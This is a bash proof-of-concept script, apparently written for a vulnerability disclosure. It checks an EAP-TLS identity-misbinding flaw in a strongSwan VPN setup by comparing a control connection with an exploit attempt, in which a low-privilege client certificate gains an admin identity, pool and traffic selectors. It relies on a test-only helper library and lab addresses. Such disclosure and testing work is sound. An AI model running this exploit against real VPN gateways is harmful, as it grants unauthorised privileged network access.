#!/usr/bin/env bash
# Run the legitimate control and/or cross-identity EAP-TLS attempt.

set -euo pipefail
PATH=/usr/sbin:/usr/bin:/sbin:/bin

if [[ ${EUID} -ne 0 ]]; then
	echo "run as root: sudo $0 [control|exploit|both]" >&2
	exit 2
fi

mode=${1:-both}
case ${mode} in
	control|exploit|both) ;;
	*) echo "usage: $0 [control|exploit|both]" >&2; exit 2 ;;
esac

service=${STRONGSWAN_SERVICE:-strongswan}
evidence_dir=/tmp/eap-tls-identity-misbinding-evidence
cert=/etc/strongswan/swanctl/x509/eap-poc-low-client.crt
mkdir -p "${evidence_dir}"

if [[ ! -r ${cert} ]]; then
	echo "missing low client certificate: ${cert}" >&2
	exit 2
fi
if ! systemctl show "${service}" --property=Environment --value |
	grep -q 'libforce-eap-tls-cert.so'; then
	echo "test-only helper is not enabled; run prepare_initiator.sh" >&2
	exit 2
fi

openssl x509 -in "${cert}" -noout -subject -issuer -ext subjectAltName |
	tee "${evidence_dir}/low-client-certificate.txt"
if ! grep -q 'low-client.eap.test' \
	"${evidence_dir}/low-client-certificate.txt"; then
	echo "unexpected client certificate identity" >&2
	exit 1
fi

run_case()
{
	local ike_name=$1
	local child_name=$2
	local expected_pool=$3
	local expected_ts=$4
	local transcript=${evidence_dir}/${ike_name}.initiate.txt
	local status=${evidence_dir}/${ike_name}.sas.txt

	swanctl --initiate --child "${child_name}" 2>&1 | tee "${transcript}"
	swanctl --list-sas > "${status}"
	cat "${status}"

	grep -q "${ike_name}" "${status}"
	grep -Eq "${expected_pool//./\\.}[0-9]+/32" "${status}"
	grep -q "${expected_ts}" "${status}"
}

if [[ ${mode} == control || ${mode} == both ]]; then
	run_case control-low control-low-child 10.250.10. 198.51.100.0/24
	echo "[CONTROL PASS] low certificate received the low policy"
fi

if [[ ${mode} == both ]]; then
	swanctl --terminate --ike control-low || true
fi

if [[ ${mode} == exploit || ${mode} == both ]]; then
	run_case exploit-admin exploit-admin-child 10.250.20. 203.0.113.0/24
	grep -q 'admin.eap.test' "${evidence_dir}/exploit-admin.sas.txt"
	echo "[VULNERABLE] low certificate was accepted with privileged IDi"
	echo "[VULNERABLE] privileged pool and traffic selector were installed"
fi

echo "Evidence saved under ${evidence_dir}"

